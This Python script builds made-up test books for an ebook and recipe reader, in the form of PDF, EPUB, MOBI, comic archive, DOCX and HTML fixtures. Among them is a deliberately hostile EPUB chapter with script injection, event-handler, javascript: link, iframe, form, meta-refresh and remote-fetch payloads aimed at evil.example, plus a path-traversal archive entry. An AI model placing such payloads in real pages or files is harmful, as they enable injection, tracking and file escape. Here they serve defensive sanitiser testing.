"""Makes the made-up test books in tests/fixtures/books/ (all text and pictures invented here; no real book is used).
Run: python3 tests/fixtures/make_books.py   Needs reportlab, Pillow, python-docx, pypdf."""
import io, os, struct, zipfile
from PIL import Image, ImageDraw, ImageFont
from reportlab.pdfgen import canvas
from reportlab.lib.utils import ImageReader
D = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'books'); os.makedirs(D, exist_ok=True)
P = lambda n: os.path.join(D, n)
def dish(w, h, c=(196, 84, 40)):
    im = Image.new('RGB', (w, h), (236, 222, 200)); d = ImageDraw.Draw(im); m = min(w, h)
    d.ellipse([w/2-m*.42, h/2-m*.42, w/2+m*.42, h/2+m*.42], fill=(250, 248, 242)); d.ellipse([w/2-m*.3, h/2-m*.3, w/2+m*.3, h/2+m*.3], fill=c)
    for i in range(7): d.ellipse([w/2-m*.2+i*m*.055, h/2-m*.1+(i % 3)*m*.07, w/2-m*.14+i*m*.055, h/2-m*.04+(i % 3)*m*.07], fill=(70, 130, 60))
    return im
def jpg(im, q=80): b = io.BytesIO(); im.save(b, 'JPEG', quality=q); return b.getvalue()
FONT = '/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf'
ING = ['3 pounds boneless pork shoulder, cut into', '2-inch chunks', '1 tablespoon kosher salt', '2 teaspoons ground cumin', '1/2 cup orange juice', '1 onion, quartered', 'For the salsa', '4 tomatillos, husked', '2 garlic cloves']
STEPS = ['1. Season the pork with the salt and cumin.', 'Put it in a Dutch oven with the onion.', '2. Pour in the orange juice. Cover and', 'cook at 300°F for 3 hours, until tender.', '3. Blend the tomatillos and garlic, and', 'spoon over the pork.']
def pdf():
    c = canvas.Canvas(P('sample-cookbook.pdf'), pagesize=(432, 612), pageCompression=1); c.setTitle('Sample Sunday Kitchen'); c.setAuthor('Test Author')
    def foot(n): c.setFont('Helvetica', 8); c.drawCentredString(216, 24, str(n))
    c.setFillColorRGB(.75, .25, .1); c.rect(0, 0, 432, 612, fill=1); c.setFillColorRGB(1, 1, 1); c.setFont('Times-Bold', 34); c.drawCentredString(216, 380, 'Sample Sunday'); c.drawCentredString(216, 340, 'Kitchen'); c.bookmarkPage('p1'); c.addOutlineEntry('Cover', 'p1', 0); c.showPage()
    c.setFont('Times-Bold', 22); c.drawString(40, 550, 'Before you start'); c.setFont('Times-Roman', 11)
    for i, l in enumerate(['This is a made-up cookbook for testing YumYum. Nothing in it comes from a real book.', 'In 1974 there were 3 kids at our table and 2 dogs under it.']): c.drawString(40, 520 - i*16, l)
    c.bookmarkPage('p2'); c.addOutlineEntry('Before you start', 'p2', 0); foot(2); c.showPage()
    # page 3: a photo on top, the list on the left, the steps on the right
    c.drawImage(ImageReader(io.BytesIO(jpg(dish(900, 480)))), 40, 400, 352, 188); c.setFillColorRGB(0, 0, 0); c.setFont('Times-Bold', 20); c.drawString(40, 374, 'ORANGE PORK CARNITAS'); c.setFont('Helvetica', 9); c.drawString(40, 356, 'Serves 6     Prep time: 20 minutes     Cook time: 3 hours')
    c.setFont('Helvetica', 8.6)
    for i, l in enumerate(ING): c.drawString(40, 332 - i*13, l)
    for i, l in enumerate(STEPS): c.drawString(226, 332 - i*13, l)
    c.bookmarkPage('p3'); c.addOutlineEntry('Main dishes', 'p3', 0); c.addOutlineEntry('Orange Pork Carnitas', 'p3', 1); foot(3); c.showPage()
    # page 4: a scan (a picture of a page, no words in the file)
    s = Image.new('RGB', (1296, 1836), (252, 250, 244)); d = ImageDraw.Draw(s); y = 130; big, sm = ImageFont.truetype(FONT, 62), ImageFont.truetype(FONT, 36)
    d.text((120, y), 'Green Rice', font=big, fill=(20, 20, 20)); y += 120; d.text((120, y), 'Serves 4', font=sm, fill=(20, 20, 20)); y += 90
    for l in ['1 cup long grain rice', '2 cups chicken broth', '1/2 cup chopped cilantro', '1 teaspoon salt']: d.text((120, y), l, font=sm, fill=(20, 20, 20)); y += 58
    y += 50
    for l in ['Rinse the rice and drain it well.', 'Bring the broth to a boil, add the rice and salt,', 'and cook covered for 18 minutes.', 'Stir in the cilantro.']: d.text((120, y), l, font=sm, fill=(20, 20, 20)); y += 58
    c.drawImage(ImageReader(io.BytesIO(jpg(s, 70))), 0, 0, 432, 612); c.bookmarkPage('p4'); c.addOutlineEntry('Sides', 'p4', 0); c.showPage()
    c.setFont('Times-Bold', 20); c.drawString(40, 550, 'QUICK SKILLET CORN'); c.setFont('Helvetica', 10)
    for i, l in enumerate(['Makes 4 servings', '', '3 cups corn kernels', '2 tablespoons butter', 'Salt', '', 'Melt the butter in a skillet. Add the corn and lime juice and cook', 'for 6 minutes, stirring. Season with salt.', '', 'Tip: Frozen corn works too.']): c.drawString(40, 520 - i*15, l)
    c.bookmarkPage('p5'); c.addOutlineEntry('Quick Skillet Corn', 'p5', 1); foot(5); c.showPage(); c.save()
    from pypdf import PdfReader, PdfWriter
    w = PdfWriter(); w.append(PdfReader(P('sample-cookbook.pdf'))); w.encrypt('secret'); w.write(P('locked.pdf'))
OPF = '''<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="i"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="i">%s</dc:identifier><dc:title>%s</dc:title><dc:creator>Test Author</dc:creator><dc:language>en</dc:language>%s</metadata><manifest><item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/><item id="css" href="css/book.css" media-type="text/css"/><item id="cov" href="img/cover.jpg" media-type="image/jpeg" properties="cover-image"/><item id="dish" href="img/dish.jpg" media-type="image/jpeg"/>%s</manifest><spine>%s</spine></package>'''
def epub(name, title, chapters, meta='', extra=None, toc=None):
    with zipfile.ZipFile(P(name), 'w', zipfile.ZIP_DEFLATED) as z:
        z.writestr(zipfile.ZipInfo('mimetype'), 'application/epub+zip')
        z.writestr('META-INF/container.xml', '<?xml version="1.0"?><container xmlns="urn:oasis:names:tc:opendocument:xmlns:container" version="1.0"><rootfiles><rootfile full-path="OPS/book.opf" media-type="application/oebps-package+xml"/></rootfiles></container>')
        items = ''.join('<item id="c%d" href="text/c%d.xhtml" media-type="application/xhtml+xml"/>' % (i, i) for i in range(len(chapters)))
        z.writestr('OPS/book.opf', OPF % (name, title, meta, items, ''.join('<itemref idref="c%d"/>' % i for i in range(len(chapters)))))
        z.writestr('OPS/nav.xhtml', '<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><body><nav epub:type="toc"><ol>' + ''.join('<li><a href="text/c%d.xhtml%s">%s</a></li>' % t for t in (toc or [])) + '</ol></nav></body></html>')
        z.writestr('OPS/css/book.css', '@import url("https://evil.example/x.css"); body{font-family:serif} h1{color:#7a2a10} .hero{background:url(https://evil.example/bg.png)} .d{background:url("../img/dish.jpg")}')
        z.writestr('OPS/img/cover.jpg', jpg(dish(600, 800, (90, 120, 60)))); z.writestr('OPS/img/dish.jpg', jpg(dish(900, 600)))
        for i, c in enumerate(chapters): z.writestr('OPS/text/c%d.xhtml' % i, c)
        for k, v in (extra or {}).items(): z.writestr(k, v)
H = '<?xml version="1.0" encoding="utf-8"?><!DOCTYPE html><html xmlns="http://www.w3.org/1999/xhtml"><head><title>x</title><link rel="stylesheet" type="text/css" href="../css/book.css"/>%s</head><body>%s</body></html>'
# a cover that is one picture inside a drawing, a contents list that only says Start, and paragraphs about the dish
def covered():
    svg='<div style="text-align: center; padding: 0pt; margin: 0pt;"><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" width="100%" height="100%" viewBox="0 0 600 800" preserveAspectRatio="none"><image width="600" height="800" xlink:href="../img/cover.jpg"/></svg></div>'
    rec=lambda t,i:'<h2>'+t+'</h2><p>'+i+'</p><p>Serves: 4</p><h3>Ingredients:</h3><p>2 large carrots</p><p>2 tablespoons butter</p><p>1 1/2 pounds chicken breast</p><p>Freshly chopped parsley</p><h3>Directions:</h3><p>Peel the carrots and slice into coins.</p><p>Melt the butter in a large pot on medium heat.</p><p>Add the chicken and simmer for 20 minutes. Top with parsley.</p><p>Nutritional Information: 359 calories, 29 g protein</p>'
    epub('sample-cover.epub','Sample Covered Book',[H%('',svg),H%('',svg.replace(' viewBox="0 0 600 800"','')),H%('','<h1>Start here</h1><p>Welcome to the book.</p>'),H%('',rec('Sample Carrot Stew','This is a cozy made-up stew. The carrots are cooked along with the chicken, then shred the meat and serve it in thirty minutes.')),H%('',rec('Sample Oven Stew','Preheat the oven to 350°F and grease a deep baking dish with a little of the butter.'))],toc=[(0,'','Start')])
def epubs():
    talk = ''.join('<p>Paragraph %d. A made-up kitchen story to fill the page, so the chapter has several screens to turn. The word tomatillo%s shows up in some of them.</p>' % (i, 's' if i % 9 == 0 else '') for i in range(1, 46))
    rec = '<h1 id="top">Weeknight Mains</h1><p>Two made-up recipes.</p><h2 id="stew">Smoky Bean Stew</h2><p><img src="../img/dish.jpg" alt="stew"/></p><p>Serves 4</p><p>Total time: 45 minutes</p><h3>Ingredients</h3><ul><li>2 cans black beans, drained</li><li>1 onion, chopped</li><li>1<sup>1</sup>/2 cups vegetable broth</li><li>1 teaspoon smoked paprika</li></ul><h3>Method</h3><ol><li>Cook the onion for 5 minutes.</li><li>Add the beans, broth and paprika. Simmer for 30 minutes.</li></ol><p>Note: It thickens overnight.</p><h2 id="toast">Garlic Toast</h2><p>Serves 2</p><ul><li>4 slices bread</li><li>2 tablespoons butter</li><li>1 clove garlic</li></ul><p>Mix the butter and garlic, spread on the bread, and broil for 2 minutes.</p>'
    bad = '<h1 onclick="parent.__pwn=1">Hostile page</h1><script>parent.__pwn=2;fetch("https://evil.example/s")</script><img src="x" onerror="parent.__pwn=3"/><img src="https://evil.example/track.png"/><iframe src="https://evil.example/f"></iframe><form action="https://evil.example/p"><input name="a"/><button>Send</button></form><svg xmlns="http://www.w3.org/2000/svg" onload="parent.__pwn=4"><image href="https://evil.example/i.svg"/><foreignObject><p>hi</p></foreignObject></svg><a href="javascript:parent.__pwn=5" id="js">js link</a> <a href="https://evil.example/out" id="ext">outside link</a> <a href="c1.xhtml#toast" id="in">inside link</a><object data="https://evil.example/o"></object><embed src="https://evil.example/e"/><p style="background:url(https://evil.example/st.png);position:fixed">styled</p><div class="hero">hero</div>'
    epub('sample-kitchen.epub', 'Sample Weeknight Book', [H % ('', '<h1>Welcome</h1>' + talk), H % ('', rec), H % ('<style>@import "https://evil.example/i.css"; p{color:#222;background:url(https://evil.example/p.png)}</style><meta http-equiv="refresh" content="0;url=https://evil.example/"/><base href="https://evil.example/"/>', bad)], toc=[(0, '', 'Welcome'), (1, '', 'Weeknight Mains'), (1, '#toast', 'Garlic Toast'), (2, '', 'Hostile page')])
    fx = lambda t, c: (H % ('<meta name="viewport" content="width=600, height=800"/>', '<div style="position:absolute;left:0;top:0;width:600px;height:800px;background:%s"><h1 style="position:absolute;left:60px;top:90px;font-size:48px">%s</h1></div>' % (c, t)))
    epub('fixed-layout.epub', 'Sample Picture Book', [fx('Page one', '#fde'), fx('Page two', '#def'), fx('Page three', '#efd')], meta='<meta property="rendition:layout">pre-paginated</meta>', toc=[(0, '', 'One')])
    epub('protected.epub', 'Sample Locked Book', [H % ('', '<p>x</p>')], extra={'META-INF/rights.xml': '<rights/>', 'META-INF/encryption.xml': '<encryption xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><EncryptedData><EncryptionMethod Algorithm="http://www.w3.org/2001/04/xmlenc#aes128-cbc"/></EncryptedData></encryption>'}, toc=[])
def mobi(name, enc=0):
    html = ('<html><head><guide></guide></head><body><h1>Pocket Suppers</h1><p>A made-up Kindle book.</p><mbp:pagebreak/><h2>Lime Shrimp</h2><p>Serves 2</p><p>1 lb shrimp</p><p>2 tablespoons butter</p><p>1 lime</p><p>Melt the butter in a skillet. Cook the shrimp for 4 minutes and squeeze the lime over it.</p></body></html>').encode()
    title = b'Sample Pocket Suppers'; L = 232; ex = b''; author = b'Test Author'; ex += struct.pack('>II', 100, 8 + len(author)) + author; exth = b'EXTH' + struct.pack('>II', 12 + len(ex), 1) + ex; exth += b'\0' * (-len(exth) % 4)
    h = bytearray(L); h[0:4] = b'MOBI'; struct.pack_into('>IIII', h, 4, L, 2, 65001, 1234); struct.pack_into('>I', h, 20, 6)
    for o in range(24, 64, 4): struct.pack_into('>I', h, o, 0xFFFFFFFF)
    struct.pack_into('>I', h, 64, 2); struct.pack_into('>II', h, 68, 16 + L + len(exth), len(title)); struct.pack_into('>I', h, 76, 9); struct.pack_into('>I', h, 88, 6); struct.pack_into('>I', h, 92, 2); struct.pack_into('>I', h, 112, 0x40); struct.pack_into('>I', h, 228, 0xFFFFFFFF)
    r0 = struct.pack('>HHIHHHH', 1, 0, len(html), 1, 4096, enc, 0) + bytes(h) + exth + title + b'\0' * 4
    recs = [r0, html]; n = len(recs); off = 78 + 8 * n + 2; pdb = b'Sample_Pocket'.ljust(32, b'\0') + struct.pack('>HHIIIIII', 0, 6, 0, 0, 0, 0, 0, 0) + b'BOOKMOBI' + struct.pack('>IIH', 1, 0, n); t = b''
    for i, r in enumerate(recs): t += struct.pack('>II', off, i); off += len(r)
    open(P(name), 'wb').write(pdb + t + b'\0\0' + b''.join(recs))
def rest():
    with zipfile.ZipFile(P('sample-comic.cbz'), 'w') as z:
        for i in (1, 2, 10): im = dish(500, 740, (40 * (i % 5), 90, 160)); ImageDraw.Draw(im).text((30, 30), 'Page %d' % i, fill=(0, 0, 0), font=ImageFont.truetype(FONT, 40)); z.writestr('p%d.jpg' % i, jpg(im))
        z.writestr('__MACOSX/._p1.jpg', b'x'); z.writestr('../escape.jpg', jpg(dish(20, 20)))
    # a CBR with its pictures stored, not packed (the plain container part of the RAR 4 format)
    import zlib
    def blk(t, flags, body, extra=b''): h = struct.pack('<BHH', t, flags, 7 + len(body)) + body; return struct.pack('<H', zlib.crc32(h) & 0xFFFF) + h + extra
    r = b'Rar!\x1a\x07\x00' + blk(0x73, 0, b'\0' * 6)
    for i in (2, 1): b = jpg(dish(400, 600, (60 * i, 120, 90))); nm = b'page%d.jpg' % i; r += blk(0x74, 0x8000, struct.pack('<IIBIIBBHI', len(b), len(b), 3, zlib.crc32(b), 0x5A21A000, 20, 0x30, len(nm), 0o100644) + nm, b)
    open(P('sample-comic.cbr'), 'wb').write(r + blk(0x7b, 0x4000, b''))
    import docx; d = docx.Document(); d.add_heading('Family Notes', 1); d.add_paragraph('Made-up family recipes.'); d.add_heading('Skillet Cornbread', 1); d.add_paragraph('Serves 8'); [d.add_paragraph(x, style='List Bullet') for x in ('1 cup cornmeal', '1 cup flour', '2 eggs', '1 cup buttermilk')]; [d.add_paragraph(x, style='List Number') for x in ('Heat the oven to 400°F.', 'Mix everything and bake for 20 minutes.')]; d.save(P('sample-notes.docx'))
    open(P('sample-notes.txt'), 'w', encoding='utf-8').write('LEMON WATER\n\nServes 1\n\n1 lemon\n2 cups water\n\nSqueeze the lemon into the water and stir it well.\n')
    open(P('sample-page.html'), 'w', encoding='utf-8').write('<!doctype html><html><head><title>Sample Saved Page</title></head><body><h1>Easy Rice</h1><script>parent.__pwn=9</script><p>1 cup rice</p><p>2 cups water</p><p>Simmer the rice in the water for 18 minutes.</p></body></html>')
    dish(900, 1200).save(P('sample-photo.png')); open(P('not-a-book.bin'), 'wb').write(bytes(range(256)) * 8)
pdf(); covered(); epubs(); mobi('sample-pocket.mobi'); mobi('protected.azw', 2); rest()
print(sorted((f, os.path.getsize(P(f))) for f in os.listdir(D)))
